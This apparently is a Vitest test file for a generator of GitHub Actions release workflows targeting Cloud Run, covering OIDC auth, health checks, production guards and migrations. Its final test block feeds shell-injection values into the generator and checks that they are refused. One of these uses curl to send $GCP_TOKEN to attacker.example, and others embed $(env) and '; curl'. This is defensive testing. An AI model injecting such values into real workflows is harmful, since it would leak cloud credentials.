import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import YAML from 'yaml';
import { projectSpecSchema } from '../../domain/spec/spec.schema.js';
import { ciReleaseTargets } from '../launch.js';
import { renderReleaseWorkflow, writeReleaseWorkflow } from '../infrastructure-engine-ci.js';

describe('Cloud Run health checks in the generated release', () => {
  const config = { environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1',
    provider: 'projects/123/locations/global/workloadIdentityPools/p/providers/g', releaseIdentity: 'release@demo-project.iam.gserviceaccount.com' };
  function workflow(iap: boolean) {
    const spec = projectSpecSchema.parse({ version: 1, project: 'demo', environments: { staging: {
      hosting: { provider: 'cloudrun', gcpProjectId: config.gcpProjectId, region: config.region }, services: { web: {
        workloadKind: 'web', public: false, ...(iap && { gcpIap: true }), healthCheckPath: '/health',
      } },
    } } });
    const env = spec.environments.staging;
    if (!env) throw new Error('Missing staging fixture');
    const services = ciReleaseTargets(env, { web: { serviceId: 'web' } }, config);
    return renderReleaseWorkflow({ ...config, services });
  }

  async function release(status: number, iap = false, uri = 'https://private.a.run.app') {
    const steps = YAML.parse(workflow(iap)).jobs.release.steps;
    const step = steps.find((s: { id?: string }) => s.id === 'release_web');
    const program = step.run.split("<<'HYPERVIBE_RELEASE'\n")[1].split('\nHYPERVIBE_RELEASE\n')[0];
    const service = { etag: 'original', uri, latestReadyRevision: 'r2', latestCreatedRevision: 'r2',
      template: { containers: [{ image: 'old' }] } };
    const requests: string[] = [];
    const fetch = async (url: string | URL, init: RequestInit = {}) => {
      const bearer = new Headers(init.headers).get('authorization');
      if (String(url).endsWith(':generateIdToken')) {
        expect(bearer).toBe('Bearer federated');
        expect(JSON.parse(String(init.body)).audience).toBe(uri);
        requests.push('mint');
        return Response.json({ token: 'service-id-token' });
      }
      if (String(url) === uri + '/health') {
        expect(init.redirect).toBe('manual');
        requests.push(bearer ?? 'anonymous');
        return new Response(null, { status });
      }
      expect(bearer).toBe('Bearer access');
      if (init.method === 'PATCH') {
        service.template.containers = JSON.parse(String(init.body)).template.containers;
        return Response.json({ done: true });
      }
      return Response.json(service);
    };
    const env = { ...step.env, GCP_TOKEN: 'access' };
    if (env.HYPERVIBE_HEALTH_FEDERATED_TOKEN) {
      const auth = steps.find((s: { id?: string }) => s.id === 'health_auth_web');
      expect(auth.with).toMatchObject({ service_account: config.releaseIdentity, workload_identity_provider: config.provider,
        token_format: 'access_token', create_credentials_file: false, export_environment_variables: false });
      expect(step.env.GCP_TOKEN).toBe('${{ steps.health_auth_web.outputs.access_token }}');
      expect(env.HYPERVIBE_HEALTH_FEDERATED_TOKEN).toBe('${{ steps.health_auth_web.outputs.auth_token }}');
      env.HYPERVIBE_HEALTH_FEDERATED_TOKEN = 'federated';
    }
    const execute = Object.getPrototypeOf(async () => {}).constructor('process', 'fetch', 'console', program);
    await execute({ env, argv: ['node', 'release.mjs', 'web', 'image', '/health', 'services', '-'] }, fetch, { log() {} });
    return requests;
  }

  it('checks ordinary private services with the release identity without a service extension', async () => {
    expect(await release(200)).toEqual(['mint', 'Bearer service-id-token']);
  });

  it.each([401, 403, 404, 503])('rejects HTTP %i on declared private health paths with and without IAP', async status => {
    for (const iap of [false, true]) await expect(release(status, iap)).rejects.toThrow('/health returned HTTP ' + status);
  });

  it('leaves a sign-in redirect at IAP without sending service credentials', async () => {
    expect(await release(302, true)).toEqual(['anonymous']);
  });

  it('refuses a non-service audience before sending any identity token', async () => {
    await expect(release(200, false, 'https://outside.example')).rejects.toThrow(/Cloud Run service URL/);
  });

  it('cannot use the release grant for a different Google account', () => {
    expect(() => renderReleaseWorkflow({ ...config, services: [{ name: 'web', resource: 'web', image: 'registry/web',
      healthPath: '/health', authHealthIdentity: 'other@demo-project.iam.gserviceaccount.com' }] })).toThrow(/release identity/);
  });
});

describe('keyless release workflow', () => {
  const workflow = renderReleaseWorkflow({
    environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1',
    provider: 'projects/123/locations/global/workloadIdentityPools/hypervibe-github/providers/github',
    releaseIdentity: 'hypervibe-release@demo-project.iam.gserviceaccount.com',
    services: [
      { name: 'web', resource: 'web-abc', healthPath: '/health', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web', generatedDockerfile: 'FROM node:22-slim\nCMD ["npm","start"]\n' },
      { name: 'worker', resource: 'worker-abc', kind: 'workerPools', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-worker', generatedDockerfile: 'FROM node:22-slim\nCMD ["npm","run","worker"]\n' },
    ],
  });
  const parsed = YAML.parse(workflow);

  it('explains a removed push trigger when preparing a local workflow for publication', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'hv-push-change-'));
    try {
      const manual = 'on: { workflow_dispatch: {} }\njobs: {}\n';
      for (const previous of ['on: push', 'on: [push, workflow_dispatch]', workflow]) {
        writeReleaseWorkflow(root, 'preview', previous);
        expect(writeReleaseWorkflow(root, 'preview', manual)).toMatchObject({
          changed: true, deployNotice: expect.stringContaining('pushing code will no longer deploy to “preview”'),
        });
      }
      for (const previous of ['on: [workflow_dispatch]', 'on: [', 'on: { workflow_dispatch: {} }\n# push:']) {
        writeReleaseWorkflow(root, 'preview', previous);
        expect(writeReleaseWorkflow(root, 'preview', manual)).not.toHaveProperty('deployNotice');
      }
    } finally { fs.rmSync(root, { recursive: true, force: true }); }
  });

  it('authenticates through OIDC with no stored secret', () => {
    expect(parsed.jobs.release.environment).toBe('staging');
    expect(parsed.permissions).toEqual({ contents: 'read', 'id-token': 'write' });
    expect(workflow).not.toMatch(/secrets\./);
    const auth = parsed.jobs.release.steps.find((step: { uses?: string }) => step.uses?.startsWith('google-github-actions/auth'));
    expect(auth.with.workload_identity_provider).toContain('workloadIdentityPools/hypervibe-github');
  });

  it('keeps production dispatch-only and binds the job to the protected production environment and reviewed ref', () => {
    const workflow = YAML.parse(renderReleaseWorkflow({ environmentName: 'production', branch: 'release', gcpProjectId: 'demo-project', region: 'us-central1',
      provider: 'projects/123/locations/global/workloadIdentityPools/p/providers/g', releaseIdentity: 'release@demo-project.iam.gserviceaccount.com', services: [] }));
    expect(workflow.on).toEqual({ workflow_dispatch: {} });
    expect(workflow.jobs.release.environment).toBe('production');
    expect(workflow.jobs.release.if).toContain('refs/heads/release');
  });

  it('uses the declared role for the live service and a preview with prod in its name', () => {
    const config = { branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1',
      provider: 'projects/123/locations/global/workloadIdentityPools/p/providers/g', releaseIdentity: 'release@demo-project.iam.gserviceaccount.com', services: [] };
    const live = renderReleaseWorkflow({ ...config, environmentName: 'storefront', production: true });
    expect(YAML.parse(live).on).toEqual({ workflow_dispatch: {} });
    expect(live).toContain('Verify production branch head');
    const preview = renderReleaseWorkflow({ ...config, environmentName: 'preprod', production: false });
    expect(YAML.parse(preview).on.push).toEqual({ branches: ['main'] });
    expect(preview).not.toContain('Verify production branch head');
  });

  it('upgrades the published production workflow with a rollback receipt for the same build and release target', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hv-production-workflow-'));
    const destination = path.join(dir, '.github/workflows/hypervibe-release-production.yml');
    try {
      fs.mkdirSync(path.dirname(destination), {recursive: true});
      fs.copyFileSync(new URL('./fixtures/production-workflows-v0.1.52/gcp.yml', import.meta.url), destination);
      const previous = YAML.parse(fs.readFileSync(destination, 'utf8'));
      const current = renderReleaseWorkflow({environmentName: 'production', branch: 'main', gcpProjectId: 'demo-project',
        region: 'us-central1', provider: 'projects/123/locations/global/workloadIdentityPools/p/providers/g',
        releaseIdentity: 'release@demo-project.iam.gserviceaccount.com',
        services: [{name: 'web', resource: 'web', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/web'}]});
      expect(writeReleaseWorkflow(dir, 'production', current).changed).toBe(true);
      const updated = YAML.parse(fs.readFileSync(destination, 'utf8'));
      const steps = updated.jobs.release.steps.filter((step: {uses?: string}) => !step.uses?.startsWith('actions/github-script@'));
      const priorSteps = previous.jobs.release.steps;
      expect(steps.slice(0, -3)).toEqual(priorSteps.slice(0, -1));
      const [release, receipt, upload] = steps.slice(-3);
      const priorRelease = priorSteps.at(-1);
      // The embedded release script now records the workload UID. Its target, digest and runtime arguments stay the same.
      const invocation = priorRelease.run.trimEnd().split('\n').at(-1);
      expect(invocation).toMatch(/^node release\.mjs web /);
      expect(release).toMatchObject({ name: priorRelease.name, env: priorRelease.env, id: 'release_web' });
      expect(release.run.trimEnd().split('\n').at(-1)).toBe(invocation);
      expect(receipt.name).toBe('Record released images');
      expect(JSON.parse(receipt.env.RELEASE_RESULTS)).toEqual([{ service: 'web', serviceId: 'projects/demo-project/locations/us-central1/services/web',
        status: 'released', resourceUid: '${{ steps.release_web.outputs.uid }}',
        imageUri: 'us-central1-docker.pkg.dev/demo-project/hypervibe/web@${{ steps.build_web.outputs.digest }}' }]);
      expect(upload).toMatchObject({ uses: 'actions/upload-artifact@v7', with: { name: 'hypervibe-release-production' } });
      expect(writeReleaseWorkflow(dir, 'production', current).changed).toBe(false);
    } finally { fs.rmSync(dir, {recursive: true, force: true}); }
  });

  it('rechecks the production source before build, migration and each service rollout', async () => {
    const services = ['web', 'worker'].map(name => ({name, resource: name, image: 'registry/' + name}));
    const steps = YAML.parse(renderReleaseWorkflow({environmentName: 'prod-eu', branch: 'release/live',
      gcpProjectId: 'project', region: 'us-central1', provider: 'projects/123/provider', releaseIdentity: 'ci@project',
      services, releaseCommand: {job: 'migrate', service: 'web'}})).jobs.release.steps;
    const earlier = 'a'.repeat(40), current = 'b'.repeat(40);
    let tip = earlier;
    const getRef = async (input: {ref: string}) => {
      expect(input.ref).toBe('heads/release/live');
      return {data: {ref: 'refs/heads/release/live', object: {type: 'commit', sha: tip}}};
    };
    let lastCheck = -1;
    for (const [index, step] of steps.entries()) {
      if (step.uses?.startsWith('actions/github-script@')) {
        expect(step.env.HYPERVIBE_SOURCE_SHA).toBe('${{ github.sha }}');
        const execute = Object.getPrototypeOf(async () => {}).constructor('github', 'context', 'process', step.with.script);
        const run = () => execute({rest: {git: {getRef}}}, {repo: {owner: 'org', repo: 'app'}, ref: 'refs/heads/release/live', sha: earlier},
          {env: {...step.env, HYPERVIBE_SOURCE_SHA: earlier}});
        tip = earlier;
        await run();
        tip = current;
        await expect(run()).rejects.toThrow(/branch/i);
        lastCheck = index;
      }
      if (step.id === 'auth') expect(lastCheck).toBeGreaterThanOrEqual(0);
      if (step.name === 'Run release command' || step.name?.startsWith('Release ')) expect(lastCheck).toBe(index - 1);
    }
  });

  // #557: only a service whose health path was declared gets the strict rule in its release step.
  it('marks the release step strict only when the service asks for it', () => {
    const steps = YAML.parse(renderReleaseWorkflow({
      environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1', provider: 'projects/123/locations/global/workloadIdentityPools/hypervibe-github/providers/github',
      releaseIdentity: 'hypervibe-release@demo-project.iam.gserviceaccount.com',
      services: [
        { name: 'web', resource: 'web-abc', healthPath: '/health', strictHealth: true, image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web' },
        { name: 'api', resource: 'api-abc', healthPath: '/', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-api' },
      ],
    })).jobs.release.steps;
    const env = (name: string) => steps.find((step: { name?: string }) => step.name === name).env;
    expect(env('Release web').HYPERVIBE_HEALTH_STRICT).toBe('1');
    expect(env('Release api')).not.toHaveProperty('HYPERVIBE_HEALTH_STRICT');
  });

  it('mounts a declared package token into each build from the repository secret of the same name', () => {
    const withToken = YAML.parse(renderReleaseWorkflow({
      environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1', provider: 'projects/123/locations/global/workloadIdentityPools/hypervibe-github/providers/github',
      releaseIdentity: 'hypervibe-release@demo-project.iam.gserviceaccount.com', packageTokenSecret: 'NODE_AUTH_TOKEN',
      services: [{ name: 'web', resource: 'web-abc', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web' }],
    }));
    const build = withToken.jobs.release.steps.find((step: { name?: string }) => step.name === 'Build web');
    expect(build.env).toEqual({ NPM_TOKEN: '${{ secrets.NODE_AUTH_TOKEN }}' });
    expect(build.run).toContain('DOCKER_BUILDKIT=1 docker build --secret id=npm_token,env=NPM_TOKEN');
  });

  it('runs the migration job on the new image, and waits for it, before any service is released', () => {
    const withMigrations = YAML.parse(renderReleaseWorkflow({
      environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1', provider: 'projects/123/locations/global/workloadIdentityPools/hypervibe-github/providers/github',
      releaseIdentity: 'hypervibe-release@demo-project.iam.gserviceaccount.com', releaseCommand: { job: 'release-command-abc', service: 'web' },
      services: [
        { name: 'web', resource: 'web-abc', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web' },
        { name: 'worker', resource: 'worker-abc', kind: 'workerPools', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-worker' },
      ],
    }));
    const names = withMigrations.jobs.release.steps.map((step: { name?: string }) => step.name).filter(Boolean);
    expect(names).toEqual(['Build web', 'Build worker', 'Run release command', 'Release web', 'Release worker', 'Record released images']);
    const migrate = withMigrations.jobs.release.steps.find((step: { name?: string }) => step.name === 'Run release command');
    expect(migrate.env.HYPERVIBE_RUN_JOB).toBe('1');
    expect(migrate.run).toContain('node release.mjs release-command-abc us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web@${{ steps.build_web.outputs.digest }} "" jobs');
    // A failed or unfinished run throws, which stops the workflow before the release steps.
    expect(migrate.run).toContain("base + ':run'");
    expect(migrate.run).toContain('No service was switched');
    expect(parsed.jobs.release.steps.some((step: { name?: string }) => step.name === 'Run release command')).toBe(false);
  });

  it('releases on push with one release at a time and an etag-guarded image-only change', () => {
    expect(parsed.on.push.branches).toEqual(['main']);
    expect(parsed.concurrency).toEqual({ group: 'hypervibe-release-staging', 'cancel-in-progress': false });
    const release = parsed.jobs.release.steps.find((step: { name?: string }) => step.name === 'Release web');
    expect(release.run).toContain("base + '?updateMask=template.containers'");
    expect(release.run).toContain('{ etag: current.etag, template: { containers } }');
    expect(release.run).toContain("node release.mjs web-abc us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web@${{ steps.build_web.outputs.digest }} '/health' services");
  });

  it('builds each service from its own generated Dockerfile when the repository has none', () => {
    const builds = ['web', 'worker'].map((name) => parsed.jobs.release.steps.find((step: { name?: string }) => step.name === `Build ${name}`).run as string);
    expect(builds[0]).toContain('.hypervibe-web.Dockerfile');
    expect(builds[1]).toContain('.hypervibe-worker.Dockerfile');
    expect(builds[0]).toContain('if [ ! -f Dockerfile ]');
    const worker = parsed.jobs.release.steps.find((step: { name?: string }) => step.name === 'Release worker').run as string;
    expect(worker).toMatch(/node release\.mjs worker-abc .+ "" workerPools/);
  });

  // #543: spec values become shell source in steps that hold the release token.
  describe('values that reach the release shell', () => {
    const base = {
      environmentName: 'staging', production: false, branch: 'main', gcpProjectId: 'demo-project', region: 'us-central1',
      provider: 'projects/123/locations/global/workloadIdentityPools/hypervibe-github/providers/github',
      releaseIdentity: 'hypervibe-release@demo-project.iam.gserviceaccount.com',
    };
    const web = { name: 'web', resource: 'web-abc', image: 'us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web' };

    it.each(['/$(curl attacker.example -d "$GCP_TOKEN")', '/health\n          curl attacker.example', '/a;env', '/a b', '//attacker.example/x', 'https://attacker.example/x', 'health'])(
      'refuses the health path %j', (healthPath) => {
        expect(() => renderReleaseWorkflow({ ...base, services: [{ ...web, healthPath }] })).toThrow(/health check path/i);
      });

    it('passes an ordinary health path, with a query, as one quoted argument', () => {
      const parsed = YAML.parse(renderReleaseWorkflow({ ...base, services: [{ ...web, healthPath: '/api/health?deep=1&x=y' }] }));
      const release = parsed.jobs.release.steps.find((step: { name?: string }) => step.name === 'Release web');
      expect(release.run).toContain("node release.mjs web-abc us-central1-docker.pkg.dev/demo-project/hypervibe/staging-web@${{ steps.build_web.outputs.digest }} '/api/health?deep=1&x=y' services");
    });

    it.each([
      ['service name', { services: [{ ...web, name: 'web; curl attacker.example' }] }],
      ['resource', { services: [{ ...web, resource: 'web-abc $(env)' }] }],
      ['image', { services: [{ ...web, image: 'registry/x:$(env)' }] }],
      ['release job', { services: [web], releaseCommand: { job: 'job`env`', service: 'web' } }],
      ['environment name', { environmentName: 'staging\nenv:', services: [web] }],
    ])('refuses a %s that is not a plain identifier', (_label, override) => {
      expect(() => renderReleaseWorkflow({ ...base, ...override })).toThrow(/not supported in a workflow/i);
    });
  });
});
